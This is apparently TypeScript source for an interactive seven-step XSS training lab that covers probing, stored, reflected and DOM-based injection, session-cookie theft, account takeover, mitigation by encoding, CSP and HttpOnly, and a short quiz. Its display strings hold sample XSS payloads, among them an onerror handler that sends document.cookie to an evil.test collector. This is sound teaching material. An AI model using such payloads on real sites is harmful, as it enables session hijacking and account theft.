import { addActionButton, addChoiceGroup, addSlider, addToggleGroup } from '../../engine/controls';
import { defineLesson } from '../../schema/lesson.schema';
import { getLessonMeta } from '../catalog';
import { createXssScene, getXssDefenseStrength, type XssState } from './scene';

export const xssLesson = defineLesson<XssState>({
  meta: getLessonMeta('xss'),
  pageDescription:
    'Interactive 7-step educational lab visualizing how Cross-Site Scripting (XSS) executes in a victim’s browser DOM and how output encoding, CSP, and HttpOnly cookies stop it.',
  stageLabel: 'LIVE BROWSER DOM PIPELINE',
  legend: [
    { label: 'HTML/Text', dotClass: 'bg-sky-400' },
    { label: 'Probe', dotClass: 'bg-amber-400' },
    { label: 'Injected JS', dotClass: 'bg-rose-400' },
    { label: 'Blocked', dotClass: 'bg-emerald-400' },
  ],
  footerText:
    'Educational simulation only — demonstrates how unescaped HTML/DOM sinks execute rogue scripts and how encoding, CSP, and HttpOnly cookies stop XSS.',
  createInitialState: () => ({
    normalComment: 'Great writeup, thanks!',
    probeKind: 'tag',
    xssType: 'stored',
    victimCount: 14,
    stealTarget: 'cookie',
    stolenCount: 5,
    impactCount: 1,
    lastImpactAction: 'POST /account/email -> changed to attacker@evil.test',
    defenses: { encoding: true, csp: true, httpOnly: true },
  }),
  slides: [
    {
      id: 1,
      phaseCode: 'PHASE 01 // BASELINE',
      category: 'Baseline Operations',
      badgeColor: 'sky',
      title: 'Normal Page Rendering',
      summary:
        'Web apps routinely display user-supplied content—like comments, usernames, or search terms. Normally, the browser renders that input as harmless text inside the Document Object Model (DOM).',
      bullets: [
        'A user posts a comment such as "Great article!" to the web server.',
        'When other visitors open the page, the browser parses the HTML and displays the text.',
        'The browser trusts ALL JavaScript running inside the page’s origin (`https://shop.example`).',
      ],
      inspectorTitle: 'Safe DOM Tree Output',
      inspectorBadge: 'TEXT NODE',
      takeaway:
        'Unlike SQLi (which attacks the server’s database), XSS turns the trusted website into a delivery vehicle that attacks other users’ browsers.',
      getInspectorLog: (s) =>
        `[COMMENT] "${s.normalComment}"\n[HTML]    <div class="comment">${s.normalComment}</div>\n[BROWSER] Parsed as plain text node | Rogue scripts: 0`,
    },
    {
      id: 2,
      phaseCode: 'PHASE 02 // SINK PROBING',
      category: 'Reconnaissance',
      badgeColor: 'amber',
      title: 'Reflection & Sink Probing',
      summary:
        'An attacker searches for inputs reflected back into HTML or passed into unsafe JavaScript sinks (like `element.innerHTML`). They submit harmless HTML tags to see if the app encodes `<` and `>` characters.',
      bullets: [
        'If `<b>hello</b>` renders in bold instead of literal text, HTML encoding is missing.',
        'Attackers test multiple contexts: HTML body, attribute quotes (`" autofocus onfocus=...`), and URL query strings.',
        'Unsafe client-side code using `innerHTML` or `document.write()` creates DOM-based XSS without even touching the server.',
      ],
      inspectorTitle: 'HTML Reflection Probe',
      inspectorBadge: 'UNESCAPED SINK',
      takeaway:
        'Whenever raw `<` or `"` characters survive intact into rendered HTML, the door is open for JavaScript execution.',
      attackTechniques: ['T1189'],
      getInspectorLog: (s) => {
        const map = {
          tag: `[PROBE] Input: <b>test</b>\n[DOM]   <p>Results for: <b>test</b></p>\n[WARN]  Rendered as BOLD HTML tag -> Output encoding MISSING!`,
          attr: `[PROBE] Input: " onfocus="alert(1)\n[DOM]   <input value="" onfocus="alert(1)">\n[WARN]  Broke out of HTML attribute context!`,
          img: `[PROBE] Input: <img src=x onerror=alert(1)>\n[DOM]   Image fails to load -> onerror JS event handler triggers!`,
        };
        return map[s.probeKind];
      },
    },
    {
      id: 3,
      phaseCode: 'PHASE 03 // INJECTION',
      category: 'Weaponization',
      badgeColor: 'amber',
      title: 'Stored vs. Reflected vs. DOM XSS',
      summary:
        'XSS arrives through three classic pathways. Choose a delivery type below to see whether the malicious script lives permanently in the database, travels inside a crafted link, or triggers purely inside client-side JS.',
      bullets: [
        'Stored (Persistent) XSS: Saved in the database (e.g., forum post) and hits every user who views the page.',
        'Reflected XSS: Embedded in a phishing link (`?q=<script>...`) and echoed straight back in the HTTP response.',
        'DOM-Based XSS: Client-side JavaScript reads `location.hash` and writes it unsafely to `innerHTML`.',
      ],
      inspectorTitle: 'Payload Placement Inspector',
      inspectorBadge: 'VECTOR SELECT',
      takeaway:
        'Stored XSS is especially dangerous because victims do not even have to click a suspicious link—merely browsing a normal page triggers the exploit.',
      attackTechniques: ['T1189', 'T1059.007'],
      getInspectorLog: (s) => {
        if (s.xssType === 'stored') {
          return `[STORED]  POST /api/comments -> Saved to DB row #409\n[PAYLOAD] Great product!<img src=x onerror="fetch('https://evil.test/c?k='+document.cookie)">\n[SCOPE]   Will execute for EVERY visitor loading /product/42`;
        }
        if (s.xssType === 'reflected') {
          return `[REFLECT] Crafted URL sent via chat/email:\n          https://shop.example/search?q=<script src="//evil.test/x.js"></script>\n[SCOPE]   Executes immediately when victim clicks the link`;
        }
        return `[DOM XSS] URL: https://shop.example/profile#<img src=x onerror=steal()>\n[JS SINK] banner.innerHTML = decodeURIComponent(location.hash.slice(1));\n[SCOPE]   Payload never even reaches the server logs!`;
      },
    },
    {
      id: 4,
      phaseCode: 'PHASE 04 // DOM EXECUTION',
      category: 'Delivery',
      badgeColor: 'rose',
      title: 'Execution in the Victim’s Browser',
      summary:
        'When the victim visits the page, their browser downloads the HTML and executes the injected script automatically. Because the script came from the trusted site’s origin, the browser grants it full Same-Origin permissions.',
      bullets: [
        'The browser has no way to tell developer-written JavaScript apart from attacker-injected JavaScript.',
        'The script runs silently in the background—the victim sees a completely normal webpage.',
        'With Same-Origin access, the script can read the DOM, intercept keystrokes, and call authenticated APIs.',
      ],
      inspectorTitle: 'Victim Browser JS Runtime',
      inspectorBadge: 'SAME-ORIGIN EXEC',
      takeaway:
        'Same-Origin Policy protects sites from OTHER domains—but XSS bypasses it completely by running INSIDE the target origin.',
      attackTechniques: ['T1059.007'],
      getInspectorLog: (s) =>
        `[ORIGIN]  https://shop.example (TRUSTED)\n[PARSER]  Encountered injected handler in ${s.xssType.toUpperCase()} context\n[RUNTIME] Attacker script executing with full DOM + Session privileges\n[VICTIMS] Active infected browser sessions: ${s.victimCount}`,
    },
    {
      id: 5,
      phaseCode: 'PHASE 05 // EXFILTRATION',
      category: 'Active Attack',
      badgeColor: 'rose',
      title: 'Session Hijacking & Token Theft',
      summary:
        'Once executing in the victim’s browser, the rogue script reads sensitive session cookies (`document.cookie`) or JWTs stored in `localStorage` and silently transmits them to the attacker’s collector server.',
      bullets: [
        'A single background `fetch()` or `new Image().src` request leaks the victim’s session token in milliseconds.',
        'Because the cookie lacks the `HttpOnly` flag, JavaScript can read it directly.',
        'No password is needed—anyone holding a valid session cookie IS that logged-in user.',
      ],
      inspectorTitle: 'Exfiltration Network Beacon',
      inspectorBadge: 'COOKIE STOLEN',
      takeaway:
        'Storing bearer tokens in `localStorage` or leaving session cookies without `HttpOnly` makes a single XSS bug an instant account takeover.',
      attackTechniques: ['T1539'],
      getInspectorLog: (s) => {
        const target =
          s.stealTarget === 'cookie'
            ? `document.cookie -> "SID=9f8a7c3e2b1d_DEMO_SESSION"`
            : `localStorage.getItem("jwt") -> "eyJhbGciOiJIUzI1NiJ9.DEMO..."`;
        return `[SCRIPT]  Reading ${target}\n[BEACON]  GET https://collector.evil.test/log?tok=9f8a7c3e... (204 No Content)\n[STATUS]  ${s.stolenCount} victim session(s) harvested silently`;
      },
    },
    {
      id: 6,
      phaseCode: 'PHASE 06 // IMPACT',
      category: 'Compromise',
      badgeColor: 'rose',
      title: 'Account Takeover & DOM Manipulation',
      summary:
        'Armed with hijacked sessions and live DOM control, the attacker can impersonate victims, perform unauthorized actions (changing account email, approving payouts), or render convincing fake re-login modals.',
      bullets: [
        'Session Replay: Attacker pastes the stolen cookie into their own browser—bypassing login and MFA.',
        'Keylogging & Fake Forms: Injected JS swaps page elements to capture credit cards or passwords.',
        'Worm Propagation: In Stored XSS, the script can automatically post itself to other users’ feeds.',
      ],
      inspectorTitle: 'Victim Session Abuse Log',
      inspectorBadge: 'ACCOUNT HIJACKED',
      takeaway:
        'XSS compromises both Confidentiality (reading private data/sessions) and Integrity (performing actions as the victim).',
      attackTechniques: ['T1539', 'T1185'],
      getInspectorLog: (s) =>
        `[ATTACKER] Replaying stolen SID=9f8a7c3e2b1d_DEMO_SESSION\n[ACTION]   ${s.lastImpactAction}\n[COUNT]    Unauthorized actions executed as victim: ${s.impactCount}`,
    },
    {
      id: 7,
      phaseCode: 'PHASE 07 // MITIGATION',
      category: 'Defense in Depth',
      badgeColor: 'emerald',
      title: 'Mitigation: Encoding, CSP & HttpOnly',
      summary:
        'Stopping XSS requires neutralizing untrusted data before it enters the DOM, restricting what scripts the browser will execute, and shielding session cookies from JavaScript access. Toggle each layer below.',
      bullets: [
        'Contextual Output Encoding converts `<`, `>`, `"` into `&lt;`, `&gt;`, `&quot;` (and uses `textContent` instead of `innerHTML`).',
        'Content Security Policy (CSP) tells the browser to block inline scripts and unknown external script domains.',
        'HttpOnly + SameSite Cookies prevent JavaScript from reading session cookies even if an XSS bug slips through.',
      ],
      inspectorTitle: 'Browser Defense Telemetry',
      inspectorBadge: 'DEFENSE ACTIVE',
      takeaway:
        'Use safe templating frameworks that auto-encode by default, enforce a strict CSP header, and mark every session cookie `HttpOnly; Secure; SameSite=Lax`.',
      getInspectorLog: (s) => {
        const active: string[] = [];
        if (s.defenses.encoding) active.push('OUTPUT_ENCODE');
        if (s.defenses.csp) active.push('STRICT_CSP');
        if (s.defenses.httpOnly) active.push('HTTPONLY_COOKIE');
        if (active.length === 0) {
          return `[EXPOSED] All XSS defenses OFF — <script> executes and steals document.cookie!\n[ACTION]  Toggle Encoding, CSP, and HttpOnly layers below.`;
        }
        const lines = [`[SHIELDS] Active: ${active.join(' + ')}`];
        if (s.defenses.encoding) lines.push(`[DOM]     &lt;img src=x onerror=...&gt; rendered safely as literal text`);
        if (s.defenses.csp) lines.push(`[CSP]     Blocked inline script execution (script-src 'nonce-8f2a')`);
        if (s.defenses.httpOnly) lines.push(`[COOKIE]  document.cookie -> "" (SID hidden by HttpOnly flag)`);
        return lines.join('\n');
      },
    },
  ],
  quiz: [
    {
      q: 'How is Stored XSS different from Reflected XSS?',
      options: [
        'Stored XSS is saved on the server (e.g., database) and affects every visitor who loads the page; Reflected XSS is delivered per-request via a crafted link',
        'Stored XSS only affects mobile phones, while Reflected XSS only affects desktops',
        'Stored XSS encrypts files on disk, while Reflected XSS floods bandwidth',
      ],
      answer: 0,
      explain:
        'Stored (Persistent) XSS persists in the app’s storage and triggers automatically for all viewers, whereas Reflected XSS bounces off a single crafted request.',
    },
    {
      q: 'What does setting the `HttpOnly` flag on a session cookie protect against during an XSS attack?',
      options: [
        'It stops the server from using HTTPS',
        'It prevents client-side JavaScript from reading the session cookie via `document.cookie`',
        'It automatically encodes all HTML comments',
      ],
      answer: 1,
      explain:
        '`HttpOnly` hides the cookie from JavaScript (`document.cookie`), dramatically reducing session-hijacking impact if an XSS flaw occurs.',
    },
    {
      q: 'What is the primary defense that prevents user input from being interpreted as HTML/JavaScript in the DOM?',
      options: [
        'Increasing server RAM',
        'Contextual output encoding (and safe DOM APIs like `textContent` instead of `innerHTML`)',
        'Hiding the page’s CSS stylesheet',
      ],
      answer: 1,
      explain:
        'Encoding special characters (`<` -> `&lt;`) and using safe text APIs ensures the browser always treats user input as data, never executable markup.',
    },
  ],
  computeTelemetry(state, idx) {
    let vector = 'NONE';
    let scripts = '0';
    let tokens = '0';
    let safety = 100;
    let status: 'healthy' | 'warn' | 'danger' = 'healthy';

    if (idx === 1) {
      vector = 'PROBE';
      safety = 84;
      status = 'warn';
    } else if (idx === 2) {
      vector = state.xssType.toUpperCase();
      scripts = '1';
      safety = 62;
      status = 'warn';
    } else if (idx === 3) {
      vector = state.xssType.toUpperCase();
      scripts = String(state.victimCount);
      safety = 35;
      status = 'danger';
    } else if (idx === 4) {
      vector = state.stealTarget.toUpperCase();
      scripts = String(state.victimCount);
      tokens = String(state.stolenCount);
      safety = 18;
      status = 'danger';
    } else if (idx === 5) {
      vector = 'HIJACK';
      scripts = String(state.victimCount);
      tokens = String(state.stolenCount + state.impactCount);
      safety = 8;
      status = 'danger';
    } else if (idx === 6) {
      const def = getXssDefenseStrength(state);
      vector = def >= 0.8 ? 'NEUTRALIZED' : def > 0 ? 'PARTIAL' : 'EXPOSED';
      scripts = state.defenses.encoding || state.defenses.csp ? '0' : '4';
      tokens = state.defenses.httpOnly || state.defenses.encoding || state.defenses.csp ? '0' : '3';
      safety = Math.round(12 + def * 88);
      status = def >= 0.8 ? 'healthy' : def >= 0.3 ? 'warn' : 'danger';
    }

    const palette = {
      healthy: { text: 'text-emerald-400', bar: 'bg-emerald-400', dot: 'bg-emerald-400' },
      warn: { text: 'text-amber-400', bar: 'bg-amber-400', dot: 'bg-amber-400' },
      danger: { text: 'text-rose-400', bar: 'bg-rose-500', dot: 'bg-rose-500' },
    }[status];

    return {
      statusLabel: 'LIVE BROWSER DOM PIPELINE',
      statusDotClass: idx === 0 ? 'bg-sky-400' : palette.dot,
      cards: [
        { label: 'Active Vector', value: vector, valueClass: status === 'healthy' ? 'text-sky-300' : palette.text },
        { label: 'Rogue Scripts', value: scripts, unit: 'exec', valueClass: palette.text },
        { label: 'Stolen Tokens', value: tokens, unit: 'sessions', valueClass: palette.text },
        {
          label: 'Browser Safety',
          value: `${safety}%`,
          valueClass: palette.text,
          bar: { pct: safety, colorClass: palette.bar },
        },
      ],
    };
  },
  renderControls({ container, state, slideIndex, refresh, toast, triggerBurst }) {
    if (slideIndex === 0) {
      addChoiceGroup(container, {
        choices: [
          { value: 'Great writeup, thanks!', label: 'Great writeup, thanks!' },
          { value: 'Fast shipping 5/5', label: 'Fast shipping 5/5' },
          { value: 'Works on Linux too', label: 'Works on Linux too' },
        ],
        value: state.normalComment,
        accent: 'sky',
        onChange: (v) => {
          state.normalComment = v;
          triggerBurst('comment');
          refresh();
        },
      });
    } else if (slideIndex === 1) {
      addChoiceGroup(container, {
        choices: [
          { value: 'tag', label: '<b> HTML Tag' },
          { value: 'attr', label: 'Attribute Break' },
          { value: 'img', label: '<img onerror>' },
        ],
        value: state.probeKind,
        accent: 'amber',
        onChange: (v) => {
          state.probeKind = v;
          refresh();
        },
      });
      addActionButton(container, {
        label: 'Test Sink',
        accent: 'amber',
        onClick: () => {
          triggerBurst('probe');
          toast('Unescaped markup reflected directly into the DOM!', 'amber');
        },
      });
    } else if (slideIndex === 2) {
      addChoiceGroup(container, {
        choices: [
          { value: 'stored', label: 'Stored XSS' },
          { value: 'reflected', label: 'Reflected XSS' },
          { value: 'dom', label: 'DOM-Based XSS' },
        ],
        value: state.xssType,
        accent: 'rose',
        onChange: (v) => {
          state.xssType = v;
          refresh();
          toast(`Switched to ${state.xssType.toUpperCase()} XSS delivery pathway.`, 'amber');
        },
      });
    } else if (slideIndex === 3) {
      addSlider(container, {
        label: 'Page Visitors:',
        min: 1,
        max: 50,
        value: state.victimCount,
        formatValue: (v) => `${v} users`,
        onChange: (v) => {
          state.victimCount = v;
          refresh();
        },
      });
    } else if (slideIndex === 4) {
      addChoiceGroup(container, {
        choices: [
          { value: 'cookie', label: 'document.cookie' },
          { value: 'jwt', label: 'localStorage JWT' },
        ],
        value: state.stealTarget,
        accent: 'rose',
        onChange: (v) => {
          state.stealTarget = v;
          refresh();
        },
      });
      addActionButton(container, {
        label: 'Simulate Beacon',
        accent: 'rose',
        onClick: () => {
          state.stolenCount++;
          triggerBurst('steal');
          refresh();
          toast(`Session ${state.stealTarget.toUpperCase()} silently exfiltrated to attacker collector!`, 'rose');
        },
      });
    } else if (slideIndex === 5) {
      addActionButton(container, {
        label: 'Change Recovery Email',
        accent: 'rose',
        onClick: () => {
          state.impactCount++;
          state.lastImpactAction = 'POST /account/email -> attacker@evil.test (200 OK)';
          triggerBurst('hijack');
          refresh();
          toast('Account recovery email hijacked using stolen session!', 'rose');
        },
      });
      addActionButton(container, {
        label: 'Inject Fake Login Modal',
        accent: 'amber',
        onClick: () => {
          state.impactCount++;
          state.lastImpactAction = 'DOM overlay rendered fake "Session Expired" password prompt';
          triggerBurst('overlay');
          refresh();
          toast('Fake login modal injected into legitimate domain DOM!', 'amber');
        },
      });
    } else if (slideIndex === 6) {
      addToggleGroup(container, {
        accent: 'emerald',
        items: [
          { key: 'encoding', label: 'Output Encoding (Primary Fix)', checked: state.defenses.encoding },
          { key: 'csp', label: 'Strict CSP Header', checked: state.defenses.csp },
          { key: 'httpOnly', label: 'HttpOnly Cookies', checked: state.defenses.httpOnly },
        ],
        onToggle: (key, next) => {
          state.defenses[key as keyof XssState['defenses']] = next;
          refresh();
          if (getXssDefenseStrength(state) === 1) {
            toast('All 3 XSS defense layers active! Browser DOM & session protected.', 'emerald');
          }
        },
      });
    }
  },
  scene: createXssScene(),
});
